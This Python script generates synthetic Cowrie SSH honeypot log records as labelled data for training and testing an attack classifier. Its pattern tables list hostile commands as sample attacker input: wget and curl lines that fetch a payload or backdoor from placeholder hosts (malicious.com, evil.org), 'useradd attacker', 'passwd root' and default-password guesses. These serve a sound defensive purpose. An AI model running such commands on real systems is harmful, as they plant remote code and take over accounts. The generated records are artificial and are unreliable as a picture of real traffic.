#!/usr/bin/env python3
"""
Generate properly formatted training and testing datasets with consistent field counts
"""

import pandas as pd
import numpy as np
from datetime import datetime, timedelta
import random

def generate_consistent_dataset(num_records, dataset_type='training'):
    """Generate dataset with consistent field structure."""
    records = []
    
    # Define consistent attack distributions
    if dataset_type == 'training':
        attack_distribution = {
            'brute_force': int(num_records * 0.40),  # 40%
            'reconnaissance': int(num_records * 0.20),  # 20%
            'malware_injection': int(num_records * 0.20),  # 20%
            'privilege_escalation': int(num_records * 0.13),  # 13%
            'normal': int(num_records * 0.07)  # 7%
        }
    else:  # testing
        attack_distribution = {
            'brute_force': int(num_records * 0.40),
            'reconnaissance': int(num_records * 0.20),
            'malware_injection': int(num_records * 0.20),
            'privilege_escalation': int(num_records * 0.14),
            'normal': int(num_records * 0.06)  # FIXED: was num_num_records
        }
    
    # Ensure total matches exactly
    total = sum(attack_distribution.values())
    if total < num_records:
        attack_distribution['brute_force'] += (num_records - total)
    elif total > num_records:
        attack_distribution['brute_force'] -= (total - num_records)
    
    # Attack patterns
    patterns = {
        'brute_force': {
            'events': ['cowrie.login.failed'],
            'usernames': ['root', 'admin', 'user', 'test', 'guest'],
            'passwords': ['123456', 'password', 'admin', '12345', 'qwerty'],
            'ips': ['185.159.128.{}', '45.95.147.{}', '91.240.118.{}']
        },
        'reconnaissance': {
            'events': ['cowrie.command.input'],
            'commands': ['ls -la', 'ps aux', 'uname -a', 'whoami', 'ifconfig'],
            'ips': ['91.243.82.{}', '193.142.146.{}', '45.142.214.{}']
        },
        'malware_injection': {
            'events': ['cowrie.command.input'],
            'commands': [
                'wget http://malicious.com/payload.sh',
                'curl -o /tmp/backdoor http://evil.org/script.sh'
            ],
            'ips': ['193.142.146.{}', '185.202.1.{}', '45.137.155.{}']
        },
        'privilege_escalation': {
            'events': ['cowrie.command.input'],
            'commands': ['sudo su -', 'passwd root', 'useradd attacker'],
            'ips': ['45.137.155.{}', '91.240.118.{}', '45.142.214.{}']
        },
        'normal': {
            'events': ['cowrie.session.connect'],
            'ips': ['192.168.1.{}', '10.0.0.{}'],
            'sessions': ['session_norm_{}']
        }
    }
    
    record_id = 1
    for attack_type, count in attack_distribution.items():
        for i in range(count):
            # Generate consistent timestamp
            base_date = datetime(2024, 1, 15) if dataset_type == 'training' else datetime(2024, 1, 16)
            timestamp = base_date + timedelta(hours=random.randint(0, 72))
            
            if attack_type == 'brute_force':
                ip = random.choice(patterns[attack_type]['ips']).format(random.randint(1, 254))
                username = random.choice(patterns[attack_type]['usernames'])
                record = {
                    'timestamp': timestamp.isoformat(),
                    'eventid': random.choice(patterns[attack_type]['events']),
                    'src_ip': ip,
                    'src_port': random.randint(40000, 60000),
                    'dst_port': 22,
                    'session': f"{dataset_type}_bf_{record_id}",
                    'username': username,
                    'password': random.choice(patterns[attack_type]['passwords']),
                    'input': '',
                    'command': '',
                    'hour': timestamp.hour,
                    'day_of_week': timestamp.weekday(),
                    'is_weekend': 1 if timestamp.weekday() >= 5 else 0,
                    'input_length': 0,
                    'message_length': 0,
                    'src_ip_encoded': hash(ip) % 100,
                    'username_encoded': hash(username) % 10,
                    'eventid_encoded': hash('cowrie.login.failed') % 5,
                    'has_input': 0,
                    'has_command': 0,
                    'is_root_user': 1 if username == 'root' else 0,
                    'is_common_user': 1 if username in ['admin', 'test'] else 0,
                    'src_port_category': 'dynamic',
                    'dst_port_category': 'system',
                    'attack_type': attack_type
                }
            elif attack_type == 'normal':
                ip = random.choice(patterns[attack_type]['ips']).format(random.randint(50, 150))
                record = {
                    'timestamp': timestamp.isoformat(),
                    'eventid': random.choice(patterns[attack_type]['events']),
                    'src_ip': ip,
                    'src_port': random.randint(40000, 60000),
                    'dst_port': 22,
                    'session': f"{dataset_type}_norm_{record_id}",
                    'username': '',
                    'password': '',
                    'input': '',
                    'command': '',
                    'hour': timestamp.hour,
                    'day_of_week': timestamp.weekday(),
                    'is_weekend': 1 if timestamp.weekday() >= 5 else 0,
                    'input_length': 0,
                    'message_length': 0,
                    'src_ip_encoded': hash(ip) % 100,
                    'username_encoded': 0,
                    'eventid_encoded': hash('cowrie.session.connect') % 5,
                    'has_input': 0,
                    'has_command': 0,
                    'is_root_user': 0,
                    'is_common_user': 0,
                    'src_port_category': 'dynamic',
                    'dst_port_category': 'system',
                    'attack_type': attack_type
                }
            else:
                ip = random.choice(patterns[attack_type]['ips']).format(random.randint(1, 254))
                command = random.choice(patterns[attack_type]['commands'])
                record = {
                    'timestamp': timestamp.isoformat(),
                    'eventid': random.choice(patterns[attack_type]['events']),
                    'src_ip': ip,
                    'src_port': random.randint(40000, 60000),
                    'dst_port': 22,
                    'session': f"{dataset_type}_{attack_type[:3]}_{record_id}",
                    'username': 'root',
                    'password': '',
                    'input': command,
                    'command': command.split()[0] if command else '',
                    'hour': timestamp.hour,
                    'day_of_week': timestamp.weekday(),
                    'is_weekend': 1 if timestamp.weekday() >= 5 else 0,
                    'input_length': len(command),
                    'message_length': len(command),
                    'src_ip_encoded': hash(ip) % 100,
                    'username_encoded': hash('root') % 10,
                    'eventid_encoded': hash('cowrie.command.input') % 5,
                    'has_input': 1,
                    'has_command': 1,
                    'is_root_user': 1,
                    'is_common_user': 0,
                    'src_port_category': 'dynamic',
                    'dst_port_category': 'system',
                    'attack_type': attack_type
                }
            
            records.append(record)
            record_id += 1
    
    # Create DataFrame and ensure consistent structure
    df = pd.DataFrame(records)
    
    # Define exact column order to ensure consistency
    column_order = [
        'timestamp', 'eventid', 'src_ip', 'src_port', 'dst_port', 'session', 
        'username', 'password', 'input', 'command', 'hour', 'day_of_week', 
        'is_weekend', 'input_length', 'message_length', 'src_ip_encoded', 
        'username_encoded', 'eventid_encoded', 'has_input', 'has_command', 
        'is_root_user', 'is_common_user', 'src_port_category', 'dst_port_category', 
        'attack_type'
    ]
    
    # Reorder columns and fill any missing with default values
    for col in column_order:
        if col not in df.columns:
            if col in ['timestamp', 'eventid', 'src_ip', 'session', 'username', 'password', 'input', 'command', 'src_port_category', 'dst_port_category']:
                df[col] = ''
            else:
                df[col] = 0
    
    df = df[column_order]
    
    # Shuffle the dataset
    df = df.sample(frac=1, random_state=42).reset_index(drop=True)
    
    return df

def main():
    """Generate both training and testing datasets."""
    print("🛡️ Generating Consistent ML Datasets")
    print("="*50)
    
    # Generate training dataset (750 records)
    print("📊 Generating training dataset (750 records)...")
    train_df = generate_consistent_dataset(750, 'training')
    
    # Verify structure
    print(f"✅ Training dataset shape: {train_df.shape}")
    print(f"✅ Training dataset columns: {len(train_df.columns)}")
    print("📈 Training distribution:")
    print(train_df['attack_type'].value_counts())
    
    # Generate testing dataset (250 records)
    print("\n🧪 Generating testing dataset (250 records)...")
    test_df = generate_consistent_dataset(250, 'testing')
    
    # Verify structure
    print(f"✅ Testing dataset shape: {test_df.shape}")
    print(f"✅ Testing dataset columns: {len(test_df.columns)}")
    print("📈 Testing distribution:")
    print(test_df['attack_type'].value_counts())
    
    # Save datasets
    train_df.to_csv('training_dataset_fixed.csv', index=False)
    test_df.to_csv('testing_dataset_fixed.csv', index=False)
    
    print(f"\n🎉 Datasets generated successfully!")
    print(f"📁 Files saved:")
    print(f"   • training_dataset_fixed.csv ({len(train_df)} records)")
    print(f"   • testing_dataset_fixed.csv ({len(test_df)} records)")
    
    # Verify file consistency
    print(f"\n🔍 Verifying file consistency...")
    train_loaded = pd.read_csv('training_dataset_fixed.csv')
    test_loaded = pd.read_csv('testing_dataset_fixed.csv')
    
    print(f"✅ Training file columns: {len(train_loaded.columns)}")
    print(f"✅ Testing file columns: {len(test_loaded.columns)}")
    print(f"✅ Column names match: {list(train_loaded.columns) == list(test_loaded.columns)}")
    
    # Show exact counts
    print(f"\n📊 Exact record counts:")
    print(f"   Training: {len(train_loaded)} records")
    print(f"   Testing:  {len(test_loaded)} records")
    print(f"   Total:    {len(train_loaded) + len(test_loaded)} records")

if __name__ == "__main__":
    main()
